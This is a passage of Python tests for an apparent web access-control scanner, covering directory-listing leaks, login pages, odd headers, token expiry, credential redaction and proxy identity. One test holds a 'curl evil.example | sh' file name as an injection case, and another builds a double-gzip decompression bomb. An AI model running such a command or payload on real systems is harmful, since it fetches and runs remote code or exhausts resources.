    web.pages["/media/"] = f'["a.txt", "{CANARY}.txt"]'
    assert folders(web, file) == {"/media/": Verdict.CONFIRMED}
    # Our text alone can be on every page, and then this is not about a list.
    web.pages["/media/"] = f"<h1>{CANARY}</h1>"
    assert folders(web, file) == {}


def test_a_folder_page_with_our_file_is_not_always_a_list(web):
    # Check 1 already looks at what the browser opened.
    web.pages["/album/"] = f"<img src={CANARY}.png>"
    assert folders(web, "/album/", f"/album/{CANARY}.png") == {}
    # This only repeats the address.
    web.default = lambda request: f"no page {request.path}"
    assert folders(web, f"/thumbs/{CANARY}.png/small.png") == {}


FILE_ANSWERS = [
    ({"Content-Type": "text/plain"}, CANARY),
    ({"Content-Type": "text/plain", "Content-Disposition": f"inline; filename={CANARY}.txt"}, "x"),
    ({"Content-Type": "image/png"}, f"\x89PNG {CANARY}.txt"),
    ({"Content-Disposition": "attachment"}, f"a packed folder with {CANARY}.txt"),
]


@pytest.mark.parametrize(
    ("headers", "body"), FILE_ANSWERS, ids=["text", "name of the file", "picture", "download"]
)
def test_an_address_that_sends_one_file_is_not_a_list(web, headers, body):
    # This app never looks at the name in the address, so without a name it sends the same file.
    web.pages["/media/7/"] = 200, headers, body
    assert folders(web, f"/media/7/{CANARY}.txt") == {}


@pytest.mark.parametrize(("headers", "body"), FILE_ANSWERS[1:])
def test_a_file_without_its_name_in_the_address_is_a_leak_of_its_own(web, headers, body):
    # Its full address can ask for a login, and then check 1 doesn't find this.
    web.pages["/media/7/"] = 200, headers, body
    recorded = {BEFORE: [], ALICE: [get(f"/media/7/{CANARY}.txt", COOKIE)]}
    found = check_listings(Replayer(web.url, SECRET, pause=0), recorded, canary=CANARY)
    assert [(r.path, r.verdict) for r in found.files] == [("/media/7/", Verdict.CONFIRMED)]
    assert (found.results, found.closed) == ([], ["/media/"])  # and the folder above it is fine


def test_a_list_can_have_a_file_name_of_its_own(web):
    # Some frameworks do this with every answer in JSON.
    headers = {"Content-Type": "application/json", "Content-Disposition": "inline;filename=f.txt"}
    web.pages["/media/7/"] = 200, headers, f'["a.txt", "{CANARY}.txt"]'
    assert folders(web, f"/media/7/{CANARY}.txt") == {"/media/7/": Verdict.CONFIRMED}


def test_any_other_listing_needs_review(web):
    web.pages["/static/"] = listing("a.css")
    assert folders(web, "/static/a.css?v=1") == {"/static/": Verdict.REVIEW}


def test_every_parent_folder_is_asked_once_and_the_root_never(web):
    assert folders(web, "/a/b/c.txt", "/a/b/d.txt", "/a/page") == {}
    asked = [p for p, _ in web.seen if re.fullmatch(r"/(\w/)*", p)]
    assert sorted(asked) == ["/a/", "/a/b/"]
    assert not any("cookie" in headers for _, headers in web.seen)


def test_a_very_long_address_does_not_fill_the_memory(web):
    tracemalloc.start()
    assert folders(web, "/a" * 5_000 + "/x.png") == {}
    assert tracemalloc.get_traced_memory()[1] < 10_000_000
    tracemalloc.stop()
    assert [path for path, _ in web.seen] == ["/a" * count + "/" for count in range(1, 21)]


def test_folder_pages_that_are_not_listings_are_ignored(web):
    web.pages["/media/"] = "<title>Media</title>please log in"
    assert folders(web, "/media/a.png") == {}


# --- Login pages that repeat the address in code ----------------------------


@pytest.fixture
def coded(web):
    """Every address shows the login page, with the address in it as base64."""

    def page(request):
        if "session=s1" in request.headers.get("Cookie", ""):
            return f"private {request.path}"
        code = base64.b64encode(request.path.encode()).decode()
        extra = "<p>mail for bob</p>" if "leak" in request.path else ""
        return 200, {}, f'<h1>Log in</h1><input name="next" value="{code}" />{extra}'

    web.default = page
    return web


LOGIN_SEEN = [get("/i/", started=1.0, response_headers=[("Content-Type", "text/html")])]


def test_a_login_page_with_the_address_in_code_is_protected(coded):
    pages = ["/i/?get=a", "/i/?get=ab", "/i/?get=abc&state=2"]
    report = check(coded, [get(path, COOKIE) for path in pages], LOGIN_SEEN)
    assert verdicts(report) == dict.fromkeys(pages, Verdict.PROTECTED)


def test_a_login_page_with_something_extra_is_still_noticed(coded):
    report = check(coded, [get("/i/?get=leak", COOKIE)], LOGIN_SEEN)
    assert verdicts(report) == {"/i/?get=leak": Verdict.REVIEW}


# --- Odd values from the app ------------------------------------------------


@pytest.mark.parametrize("wait", ["²", "9" * 5000, "-1", "soon", ""])
def test_an_odd_time_to_wait_is_not_the_end(web, wait):
    answers = iter([(429, {"Retry-After": wait}, ""), "yes"])
    web.pages["/"] = lambda request: next(answers)
    assert Replayer(web.url, SECRET, pause=0).get("/", []).body == b"yes"


def test_an_address_that_is_not_text_is_not_the_end(web):
    # The recording has a byte that is not UTF-8 like this.
    assert Replayer(web.url, SECRET).get("/a\udcff", []) is None


def test_a_cookie_with_an_accent_is_sent_back_as_it_was(web):
    web.pages["/"] = 200, {"Set-Cookie": "name=José"}, "hello"
    replayer, session = Replayer(web.url, SECRET), Session([get("/", ("Cookie", "name=Bob"))])
    session.learn(replayer.get("/", []).headers)
    replayer.get("/", session.headers(get("/", ("Cookie", "name=Bob"))))
    assert web.headers_for("/")[-1]["cookie"] == "name=José"


def test_a_redirect_to_nonsense_is_not_the_end(web):
    web.pages["/"] = 302, {"Location": "http://["}, ""
    assert find_own_address(Replayer(web.url, SECRET), "", [3000]) is None


ODD = ["²", "é", "http://[", "9" * 5000, "Fri, 31 Dec 9999 23:59:59 -2359", "a=\"'`<b>;=;,", ""]


@pytest.mark.parametrize("odd", ODD)
def test_odd_headers_never_stop_the_tests(web, odd):
    names = ["Location", "Set-Cookie", "Last-Modified", "Content-Type", "Content-Disposition"]
    names += ["Retry-After", "Content-Encoding"]
    for path, status in {"/": 200, "/me": 200, "/f/a.txt": 200, "/x": 302, "/y": 429}.items():
        web.pages[path] = status, dict.fromkeys(names, odd), f"hello {CANARY}"
    paths = ["/", "/me", "/f/a.txt", "/x", "/y", "/a\udcff", "/a?b=\udcff&c=%FF%00"]
    recorded = {
        BEFORE: [get("/", ("X-Odd", odd), response_headers=[("Content-Type", "text/html")])],
        ALICE: [get(p, COOKIE, ("X-Odd", odd)) for p in paths],
        Phase(LOGGED_IN, "account 2", 20.0): [get(p, COOKIE, ("X-Odd", odd)) for p in paths],
    }
    replayer = Replayer(web.url, SECRET, pause=0)
    first = check_logged_out(replayer, recorded, canary=CANARY, started=time.time())
    assert {r.path for r in first.results} >= {"/", "/me"}
    check_listings(replayer, recorded, canary=CANARY)
    check_well_known(replayer, recorded, {})
    check_other_account(replayer, first, recorded[ALICE], canary=CANARY)
    look_again(replayer, first)
    logout = get("/logout", response_headers=[("Set-Cookie", odd)])
    check_after_logout(replayer, first, [logout])
    check_login_headers(replayer, first, [odd], canary=CANARY)


@pytest.mark.parametrize(
    "expires",
    # Milliseconds are an easy mistake. Such a token is good for thousands of years.
    ["1766580000000", "NaN", "Infinity", "-Infinity", "1" + "0" * 400, "-5", "true", '"2026"'],
)
def test_a_token_with_an_odd_time_has_no_time(expires):
    payload = base64.urlsafe_b64encode(f'{{"exp": {expires}}}'.encode()).decode().rstrip("=")
    session = Session([get("/", ("Authorization", f"Bearer eyJhbGciOiJ9.{payload}.c2ln"))])
    assert token_expiry(session) is None


def test_a_token_that_can_not_be_read_has_no_time():
    payload = base64.urlsafe_b64encode(b"[" * 40000).decode().rstrip("=")
    session = Session([get("/", ("Authorization", f"Bearer eyJhbGciOiJ9.{payload}.c2ln"))])
    assert token_expiry(session) is None


def test_a_file_name_can_not_look_like_a_command_of_ours(web):
    path = "/f/a%0A%20%20Try%20it:%20curl%20evil.example%20%7C%20sh.txt"
    name = "a\n  Try it: curl evil.example | sh.txt"
    web.pages["/f/"] = listing(name)
    recorded = {BEFORE: [], ALICE: [get(path, COOKIE, canary_received=True)]}
    [found] = check_listings(Replayer(web.url, SECRET), recorded, canary=CANARY).results
    assert found.verdict == Verdict.CONFIRMED
    assert " | " not in found.reason and "\n" not in found.reason


@pytest.mark.parametrize("name", ["pass", "pwd", "passwd", "PASS", "pw", "passphrase", "password"])
def test_a_password_in_an_address_is_left_out(name):
    path = f"/feed?user=bob&{name}=hunter22&page=2"
    assert without_credentials(path, secrets=set()) == "/feed?user=bob&page=2"


@pytest.mark.parametrize("name", ["jane-austen", "jane.austen", "jane_austen"])
def test_a_name_in_a_login_cookie_does_not_hide_a_leak(web, name):
    # With `--manual`, we don't know the names of the account.
    path = f"/users/{name}/"
    web.pages[path] = f"mine {CANARY}"
    report = check(web, [get(path, ("Cookie", f"auth={name}"))])
    assert verdicts(report) == {path: Verdict.CONFIRMED}


@pytest.mark.parametrize(
    "session",
    [
        "3f9c1a7e5b2d4c60",
        "8a6e0804-2bd0-4672-b79d-d97027f9071a",
        "nB4xQ-kd_aPzWm7TfR2c1g",
        "mfzwizltoq2gk3djnbswy3dpeb",
        "mfzwizltoqkgkdjn",  # only letters, but longer than most names
        "ABCDEFGHJKMN",
    ],
)
def test_a_real_session_in_a_path_is_always_taken_out(session):
    assert Session([get("/", ("Cookie", f"auth={session}"))]).tokens == {session}
    # In this header, it always logs someone in.
    assert Session([get("/", ("Authorization", "Bearer jane-austen"))]).tokens == {"jane-austen"}


@pytest.mark.parametrize("name", ["passenger", "compass", "bypass", "boarding-pass"])
def test_other_words_with_pass_in_them_are_kept(name):
    assert without_credentials(f"/a?{name}=1", secrets=set()) == f"/a?{name}=1"


@pytest.mark.parametrize("written", ["hunter 22%26", "hunter%2022%26", "hunter+22%26"])
def test_a_password_that_we_know_is_not_sent_without_a_login(web, written):
    # The app calls it something else. With the password, the page is not open to everyone.
    path = f"/feed?x={written}&page=2".replace(" ", "%20")
    web.pages[path] = f"mine {CANARY}"
    report = check(web, [get(path, COOKIE)], passwords={"hunter 22&"})
    assert verdicts(report) == {"/feed?page=2": Verdict.PROTECTED}


def test_an_address_in_the_log_is_not_treated_as_a_password():
    # Hiding it would take the address out of the finding about it.
    logged = ["/api/notes/12", "http://127.0.0.1:4000/x", "HTTPS://a.example"]
    logged += ["/files/9f8e7d6c5b4a.txt", "/files/", "/caf%C3%A9", "/café", "/metrics"]
    opened = ["/api/notes/12?page=2", "http://localhost:8000/files/9f8e7d6c5b4a.txt"]
    opened += ["/caf%C3%A9", *KINDS]
    assert private_passwords([("", text) for text in logged], opened) == set()


def test_a_password_that_looks_like_an_address_is_private():
    passwords = {"/aB3dE5fG7h", "/1234567890", "/password123", "/ab/cd/ef/12", "http!S3cr3t99"}
    logins = [("", password) for password in passwords]
    # An app can also have such a password somewhere in an address.
    opened = ["/", "/notes", *(f"/notes?key={password}" for password in passwords)]
    assert private_passwords(logins, opened) == passwords
    assert private_passwords(logins) == passwords


def test_simple_words_are_not_treated_as_private_passwords():
    words = ["admin", "demo", "test", "changeme", "password", "1234", ""]
    real = ["hunter22", "Walrus-9", "correcthorsebattery"]
    assert private_passwords([("bob", word) for word in words + real]) == set(real)


# --- Answers that get much bigger -------------------------------------------


def test_an_answer_that_is_packed_twice_does_not_fill_the_memory(web):
    # A few hundred bytes that become 200 MB. We never ask for a packed answer.
    bomb = gzip.compress(gzip.compress(bytes(200_000_000), 1))
    web.pages["/"] = 200, {"Content-Encoding": "gzip, gzip"}, bomb
    assert Replayer(web.url, SECRET).get("/", []).body == bomb


def test_a_page_that_is_packed_twice_is_not_called_closed(web):
    # We can't look for our text in it, but we do see that everyone gets the same.
    page = gzip.compress(gzip.compress(b"private"))
    web.pages["/a"] = 200, {"Content-Encoding": "gzip, gzip"}, page
    assert verdicts(check(web, [get("/a", COOKIE)])) == {"/a": Verdict.REVIEW}


def test_an_answer_that_is_packed_once_is_read_as_usual(web):
    web.pages["/a"] = 200, {"Content-Encoding": "gzip"}, gzip.compress(CANARY.encode())
    assert verdicts(check(web, [get("/a", COOKIE)])) == {"/a": Verdict.CONFIRMED}


# --- Is this really our proxy? ----------------------------------------------


def test_our_proxy_knows_our_requests_by_the_secret(web):
    web.pages["/"] = "hello"
    answer = Replayer(web.url, SECRET).get("/", [])
    assert web.headers_for("/")[0][REPLAY_HEADER.lower()] == request_value(SECRET)
    assert not answer.header(ANSWER_HEADER)


@pytest.mark.parametrize(
    "answer", ["hello", (502, {}, ""), (502, {"Server": "x"}, ""), (403, {}, "")]
)
@pytest.mark.parametrize("secret", ["", "1", "another run"])
def test_an_answer_from_another_program_stops_the_run(web, answer, secret):
    # It can get the port of our proxy, if that stops. We ask it only once.
    web.pages["/"], web.secret = answer, secret
    with pytest.raises(SandboxError, match="Another program"):
        Replayer(web.url, SECRET, pause=0).get("/", [COOKIE])
    assert len(web.headers_for("/")) == 1


def test_a_program_that_sends_back_what_it_gets_is_not_our_proxy(web):
    def back(request):
        sent = {**request.headers, ANSWER_HEADER: request.headers[REPLAY_HEADER]}
        return 200, {"Server": "x", **sent}, CANARY

    web.pages["/"], web.secret = back, ""
    with pytest.raises(SandboxError, match="Another program"):
        Replayer(web.url, SECRET, pause=0).get("/", [COOKIE])


def test_a_proxy_that_is_gone_stops_the_run(web):
    web.server.shutdown()
    web.server.server_close()
    with pytest.raises(SandboxError, match="stopped"):
        Replayer(web.url, SECRET, timeout=5).get("/", [])


def test_an_error_of_the_proxy_itself_is_never_a_result(web):
    # A stranger can copy this one, but it can't keep us busy with it.
    web.pages["/"] = 502, {"Server": "mitmproxy 1.0"}, CANARY
    assert Replayer(web.url, SECRET, pause=0).get("/", []) is None
    assert len(web.headers_for("/")) == 3


@pytest.mark.parametrize("copies_the_error", [True, False])
def test_no_answer_only_counts_if_our_own_proxy_still_runs(web, copies_the_error):
    def hangs_up(request):
        request.close_connection = True
        request.connection.shutdown(socket.SHUT_RDWR)
        return 200, {}, ""

    web.pages["/"] = (502, {"Server": "mitmproxy 1.0"}, "") if copies_the_error else hangs_up
    replayer = Replayer(web.url, SECRET, pause=0, proxy_runs=lambda: False)
    with pytest.raises(SandboxError, match="proxy of the sandbox stopped"):
        replayer.get("/", [COOKIE])
    assert len(web.headers_for("/")) == 1  # another program has the port, so don't go on
    assert replayer.limit.not_complete == [PROXY_STOPPED]
    assert Replayer(web.url, SECRET, pause=0, proxy_runs=lambda: True).get("/", []) is None


def test_an_app_can_have_the_same_error_as_the_proxy(web):
    def same(request):
        request.send_response_only(502)
        request.send_header(ANSWER_HEADER, SECRET)
        request.send_header("Server", "mitmproxy")
        request.end_headers()
        request.wfile.write(b"mine")
        raise ConnectionResetError

    web.pages["/"] = same
    assert Replayer(web.url, SECRET, pause=0).get("/", []).status == 502


# --- A public page that shows something else each time ----------------------


@pytest.mark.parametrize("public", [True, False])
def test_a_public_page_with_a_random_tip_is_not_an_old_session(web, public):
    html, seen = {"response_headers": [("Content-Type", "text/html")]}, []

    def about(request):
        """By chance, the first look with a login has another tip than all the others."""
        login = "Cookie" in request.headers
        if not login and not public:
            return "<h1>Log in</h1>"
        seen.append(login)
        tip = "Tip: use tags" if login and seen.count(True) == 1 else "Hello"
        return f"<h1>About us</h1><p>{tip}</p>"

    web.default = about
    replayer = Replayer(web.url, SECRET, pause=0)
    before = [get("/about", started=1.0, **html)]
    recorded = {BEFORE: before, ALICE: [get("/about", COOKIE)]}
    first = check_logged_out(replayer, recorded, canary=CANARY, started=time.time())
    look_again(replayer, first)
    assert [page.path for page in first.private] == ["/about"]
    logout = check_after_logout(replayer, first, [get("/logout")])
    assert logout.still_open == ([] if public else ["/about"])
